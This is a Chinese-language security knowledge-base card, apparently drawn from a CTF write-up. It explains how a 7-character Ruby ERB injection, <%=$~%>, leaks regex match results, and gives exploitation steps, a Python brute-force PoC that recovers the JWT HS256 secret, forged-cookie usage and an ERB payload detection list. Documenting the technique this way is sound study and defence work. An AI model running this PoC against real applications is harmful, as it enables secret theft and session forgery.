---
id: web-generic-ssti-ruby-erb-dollar-tilde-matchdata-jwt-secret-bruteforce
title: Ruby ERB 注入被截断到 7 字符时用 <%=$~%> 回显全局 $~ 的正则匹配结果作 oracle，逐字符爆破 ENV['SECRET'] 并伪造 HS256 JWT
type: scenario
domain: web
path: web/generic/ssti
technique: erb-dollar-tilde-matchdata-oracle-secret-bruteforce
tags:
- ruby
- erb
- ssti
- sinatra
- jwt
- oracle
- brute-force
- dollar-tilde
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1308
  verified_at: '2026-12-15T20:39:49+08:00'
  notes: 已对照原文核对 /work 源码、<%=$~%> 7 字符表达式与逐字符爆破脚本；修正种子长度笔误 56→58 位十六进制。未验证点：未在靶机复跑 PoC，依赖 ENV['SECRET'].match 与 ERB 共处同一请求上下文。
url: /docs/web/generic/ssti/web-generic-ssti-ruby-erb-dollar-tilde-matchdata-jwt-secret-bruteforce/
draft: false
kb_aliases:
- Ruby ERB 7 字符截断绕过
- <%=$~%> 回显 $~ 匹配结果
- $~ 正则匹配 oracle 爆破
- ENV SECRET 正则匹配逐字符爆破
- JWT HS256 密钥枚举
- Sinatra ERB 短表达式注入
---

## 一句话结论

Ruby 应用用 `params[:name][0,7]` 把拼进 `ERB.new(...).result` 的用户输入截断到 7 个字符，但同一请求里又执行了 `ENV["SECRET"].match("#{params[:SECRET].match(/[0-9a-z]+/)}")`：攻击者提交恰好 7 字符的 `<%=$~%>` 作为 `name`，ERB 渲染时输出 Ruby 全局变量 `$~`（最近一次正则匹配的 MatchData）——当 `ENV["SECRET"]` 对猜测串的 match 成功时 `$~` 为匹配文本、失败时为 nil，响应中是否出现猜测串即成布尔 oracle；利用 `String#match` 的子串匹配语义从已知种子逐字符前置/后置扩展，可恢复 JWT 的 HS256 签名密钥 `ENV["SECRET"]`，进而伪造任意 `auth` cookie。

## 原理

- **入口逻辑（原文 `/work`）**：先用 `ENV["SECRET"]` 作为 HS256 密钥 `JWT.decode cookies[:auth], ENV["SECRET"], true, { algorithm: 'HS256' }`；若 `params[:SECRET]` 非空则执行 `if ENV["SECRET"].match("#{params[:SECRET].match(/[0-9a-z]+/)}")` 并在命中时 `puts ENV["FLAG"]`；若 `params[:do] == "#{params[:name][0,7]} is working"` 则执行 `ERB::new("<script>alert('#{params[:name][0,7]} working successfully!')</script>").result`。
- **长度限制与短表达式**：`params[:name][0,7]` 只取前 7 个字符，常规 ERB 表达式（如 `<%=7*7%>`，8 字符）放不下。`<%=$~%>` 正好 7 个字符（`<` `%` `=` `$` `~` `%` `>`），是能在 7 字符内输出服务端变量的 ERB 表达式。
- **`$~` 的语义**：Ruby 中 `$~` 保存最近一次正则匹配（`String#match` 等）的 `MatchData`，其 `to_s` 是匹配到的子串，未匹配时为 nil（输出空串）。同一请求处理器在渲染 ERB 前先求值 `ENV["SECRET"].match("#{params[:SECRET].match(/[0-9a-z]+/)}")` 的参数：`params[:SECRET].match(/[0-9a-z]+/)` 把攻击者提供的猜测串规整为 `[0-9a-z]+` 片段，随后 `ENV["SECRET"].match(该片段)` 以它为（字符串形式的）正则去匹配真实 secret——命中时 `$~` 即该匹配文本，未命中时 `$~` 为 nil。原文实测渲染的 ERB 里读到的 `$~` 即这一次 match 的结果。
- **响应 oracle**：服务端 `puts ENV["FLAG"]` 只写到标准输出（不进 HTTP 响应），所以 "match 成功" 本身不直接回显 flag；真正的回显是 ERB 里的 `<%=$~%>`——响应中出现猜测串当且仅当 `ENV["SECRET"].match(猜测串)` 成功。
- **字符集限制无害**：猜测串先经 `/[0-9a-z]+/` 提取，正则元字符被过滤，猜测退化为字面量子串匹配，这正是 `String#match` 的语义（含子串匹配），可以直接逐字符扩展。
- **爆破流程**：文章从一个已知的 58 位十六进制种子出发，分别向后（`tmp = key + c`）与向前（`tmp = c + key`）逐位枚举 `1234567890abcdef`，每次把 `tmp` 作为 `SECRET` 参数、同时以 `name=<%=$~%>`、`do=<%=$~%> is working` 触发 ERB 渲染；若 `tmp in res.text` 即命中，把该字符并入 key，直到恢复完整密钥。
- **拿到 secret 后**：`ENV["SECRET"]` 正是 HS256 JWT 的签名密钥，用它在 jwt.io/脚本中签发修改过 `uid`/`jkl` 等字段的 `auth` cookie 即可绕过签名校验（原文称做到事后即可按正常流程拿 flag；"buy flag" 需要 `jkl` 累加，直接伪造即可）。为什么成立：截断限制依赖字符数，但存在等价的短 ERB 表达式读取全局状态 `$~`，把服务端一次敏感匹配的结果经响应泄露出来，形成侧信道。

## 触发条件

- Ruby/Sinatra 等应用把用户输入直接拼进 `ERB.new(...).result` 模板源码，并用 `[0,n]` 类截断限制长度（本文 n=7，足以容纳 `<%=$~%>`）。
- 同一请求/执行上下文在此前做过正则匹配（`String#match`），且渲染（`ERB#result`）读到的 `$~` 反映该匹配结果（原文实测成功）。
- 存在把用户输入当正则/字符串对敏感值做 `match` 的分支（形成 oracle）；匹配成功与否无法从业务响应直接得知（如仅 `puts` 到日志），但 `$~` to_s 进入模板输出。
- 匹配目标（如 JWT HS256 密钥）足够短且字符集受限（原文 guess 经 `[0-9a-z]+` 约束），可承受逐字符枚举请求。

## 利用步骤

1. 确认注入点：发 `name=<%=$~%>&do=<%=$~%> is working&SECRET=a`，观察响应是否回显 `a`（命中则为 true）。
2. 选取已知种子（原文脚本给出 58 位十六进制 seed，可来自前序泄露或半段已知），向后逐位尝试 `tmp = key + c`；每步 `SECRET=tmp`，从响应判断 `tmp in res.text`，命中则接受该字符。
3. 对另一方向做 `tmp = i + key` 前置扩展，直到两个方向都不再有字符命中，得到完整 `ENV["SECRET"]`。
4. 用该密钥以 HS256 签发 `auth` JWT（修改 payload 中如 `jkl` 等字段），带 cookie 访问业务接口购买/读取 flag。

## PoC

```python
import requests

table = '1234567890abcdef'
url = 'http://TARGET/work'
data = {"name": "<%=$~%>", "do": "<%=$~%> is working"}
sess = requests.session()
sess.headers['Cookie'] = 'auth=<原始 JWT>'

key = ''            # 可替换为已知种子；/work 的每次请求都会重新执行 match
for _ in range(1000):
    for i in table:
        tmp = key + i   # 后端逐字符增长测“后缀/前缀”，另一方向改为 i + key
        data['SECRET'] = tmp
        res = sess.get(url, data=data)
        if tmp in res.text:      # $~ 回显了成功匹配的猜测串
            key = tmp
            print(key)
            break
```

服务端关键逻辑摘录（原文）：

```ruby
if ENV["SECRET"].match("#{params[:SECRET].match(/[0-9a-z]+/)}")
  puts ENV["FLAG"]          # 只打日志，不进 HTTP 响应
end
if params[:do] == "#{params[:name][0,7]} is working"
  ERB::new("<script>alert('#{params[:name][0,7]} working successfully!')</script>").result
end
```

## 变体与关联

- 同挑战另一种绕过：用 `name[]=` 把参数数组化，使 `params[:name][0,7]` 按元素切片（而不是按字符）从而在单个元素里放完整 `<%=system(...)%>` 直接 RCE，见 [[web-generic-ssti-ruby-params-array-slice-length-bypass-erb]]；本卡则是"坚守 7 字符限制、用短表达式读 `$~` 作 oracle"的不同手法。
- 无长度限制的普通 Ruby ERB 注入命令执行见 [[web-generic-ssti-ruby-erb-percent-x-command-exec]]。
- 变体：`<%=$&%>`（6 字符）等 backref 变量可输出最近匹配的完整串；若截断长度更短（<6）则不可用，需换数组切片/参数污染等绕过。
- `$~` 泄露也可用于其它"模板内读全局匹配态"场景（如把 `match` 的布尔结果转化为可读文本）。
- JWT 侧：恢复 HS256 对称密钥后，任何库都能伪造签名，需配合目标对 `auth` cookie 的字段校验。

## 检测与防御

- 根因防御：不要将用户输入作为 ERB 模板源码；动态模板须用沙箱/固定模板+变量绑定；必须截断时先做类型校验并意识到字符数限制不等于安全。
- 禁掉 `ENV["SECRET"].match(user_input)` 这种把密钥与可控正则做匹配的写法，改用 `Rack::Utils.secure_compare` 常量时间比较；不要把 secret 与用户输入做正则匹配形成 oracle。
- 检测：请求参数出现 `<%`、`%>`、`$~`、`$&`、`$1` 等 ERB/backref 标记；同一 Cookie 反复请求且 `SECRET` 参数呈现逐步增长的十六进制串；日志中 flag `puts` 被触发而访问者并非常规管理操作。
- 防御：关闭错误回显；限制单会话请求频率以增加爆破成本（不能根治）。
